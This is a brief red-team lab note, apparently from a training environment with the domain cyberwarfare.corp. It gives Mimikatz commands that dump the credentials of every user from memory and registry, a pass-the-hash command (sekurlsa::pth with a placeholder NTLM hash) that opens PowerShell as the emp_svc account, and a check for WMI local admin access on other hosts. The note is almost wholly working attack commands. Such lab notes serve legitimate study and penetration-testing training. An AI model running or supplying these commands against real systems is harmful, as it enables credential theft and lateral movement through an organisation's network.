### LocalPrivesc - Mimikatz

- Dump creds of all the users present in the machine
- Perform pass the hash attack to open a powershell with the privs of a specific user of interest
- Check that user's WMILocalAdminAccess

```sh
Invoke-Mimikatz -DumpCreds -Verbose #dumps creds of all the users in memory and registry hives, needs higher privs
# earlier the employee machine was not in the localadministrators group, we had to add it 
# only then dumping of creds from memory/registry is possible else not
# Pass the Hash Attack
Invoke-Mimikatz -Command \
'" 
    sekurlsa::pth
    /user:emp_svc
    /domain:cyberwarfare.corp
    /rc4:<ntlm-hash>
    /run:powershell.exe
"'
Import-Module Find-WMILocalAdminAccess
Find-WMILocalAdminAccess -Verbose #emp_svc has appserver's access
```